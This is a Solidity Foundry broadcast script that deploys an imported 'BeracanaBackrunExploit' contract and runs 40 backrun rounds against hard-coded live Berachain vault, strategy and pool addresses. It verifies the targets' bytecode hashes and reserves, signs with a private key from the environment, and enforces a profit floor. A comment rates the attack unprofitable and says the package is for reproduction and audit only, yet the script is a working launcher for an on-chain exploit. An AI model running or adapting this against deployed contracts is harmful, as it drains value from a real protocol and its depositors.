// SPDX-License-Identifier: MIT
pragma solidity 0.8.23;

import {BeracanaBackrunExploit} from "../src/BeracanaBackrunExploit.sol";

interface Vm {
    function envUint(string calldata name) external view returns (uint256);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}
interface IERC20ViewB {
    function balanceOf(address) external view returns (uint256);
}
interface IPoolViewB {
    function fee() external view returns (uint24);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

/// @notice Guarded Foundry broadcast script for EX-113 (Berachain, chain id 80094).
/// @dev Reads PRIVATE_KEY from env; run WITHOUT --broadcast for dry-run simulation. Never stores keys.
///      VERDICT IS NO-GO: max total on-chain net ~0.079 USD (absolute iBGT ceiling ~2.28 USD < 5 USD;
///      bridge/CEX ETH repatriation fixed fee > profit), so this package is reproducible/auditable only.
contract Execute {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 80094;
    address constant VAULT = 0x9A6125b077F1bAf6F7F4936DEDC5C2765393b867;
    address constant STRATEGY = 0x78beda3a06443f51718d746aDe95b5fAc094633E;
    address constant SHALLOW = 0x03Ea726B2fcF01C9819A9ECAACc81f3Aa1cBd89B;
    address constant DEEP = 0x12bf773F18cEC56F14e7cb91d82984eF5A3148EE;
    address constant IBGT = 0xac03CABA51e17c86c921E1f6CBFBdC91F8BB2E6b;
    address constant WBERA = 0x6969696969696969696969696969696969696969;

    bytes32 constant VAULT_HASH = 0x24e447292174C762DC674a65358eAe443D5D14039bf980c879710b83fb4936e0;
    bytes32 constant STRATEGY_HASH = 0x708Ec275eF3319cC68bb0d25B8d37e03009cDE345f5dcc4d2bdf1f3b9048043b;
    bytes32 constant SHALLOW_HASH = 0x98F957e627c9cF9F04028F5e954b20D3EbE591E16b8aeecde24c5dec40eaa851;
    bytes32 constant DEEP_HASH = 0x0Fdbb7c94051e64e490fD3b59EFdB13aef6DD5cD66eaf462b61169c4b8f3229c;

    uint256 constant Y = 0.13 ether; // WBERA per round
    uint256 constant ROUNDS_PER_CALL = 20; // ~22M gas per call, under 36M block gas limit
    uint256 constant MIN_TOTAL_PROFIT = 1 ether; // live expected ~1.236 WBERA over 34 rounds
    uint256 constant MIN_BALANCE = 0.2 ether; // 0.13 inventory + first-call gas

    function run() external {
        require(block.chainid == CHAIN_ID, "WRONG_CHAIN_ID_EXPECT_80094");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(keccak256(VAULT.code) == VAULT_HASH, "VAULT_CODE_CHANGED");
        require(keccak256(STRATEGY.code) == STRATEGY_HASH, "STRATEGY_CODE_CHANGED");
        require(keccak256(SHALLOW.code) == SHALLOW_HASH, "SHALLOW_CODE_CHANGED");
        require(keccak256(DEEP.code) == DEEP_HASH, "DEEP_CODE_CHANGED");
        require(IPoolViewB(SHALLOW).fee() == 20000 && IPoolViewB(SHALLOW).token0() == WBERA && IPoolViewB(SHALLOW).token1() == IBGT, "SHALLOW_POOL_MISMATCH");
        require(IPoolViewB(DEEP).fee() == 3000 && IPoolViewB(DEEP).token0() == WBERA && IPoolViewB(DEEP).token1() == IBGT, "DEEP_POOL_MISMATCH");
        require(IERC20ViewB(WBERA).balanceOf(SHALLOW) >= 35 ether, "SHALLOW_WBERA_LOW");
        require(IERC20ViewB(IBGT).balanceOf(SHALLOW) >= 40 ether, "SHALLOW_IBGT_LOW");
        require(IERC20ViewB(IBGT).balanceOf(STRATEGY) >= 890 ether, "STRATEGY_REWARDS_LOW");
        require(sender.balance >= MIN_BALANCE, "INSUFFICIENT_BERA");

        vm.startBroadcast(pk);
        BeracanaBackrunExploit helper = new BeracanaBackrunExploit();
        uint256 p1 = helper.runRounds{value: Y}(Y, ROUNDS_PER_CALL, 0);
        uint256 p2 = helper.runRounds{value: Y}(Y, ROUNDS_PER_CALL, 0);
        require(p1 + p2 >= MIN_TOTAL_PROFIT, "PROFIT_BELOW_FLOOR");
        vm.stopBroadcast();
    }
}
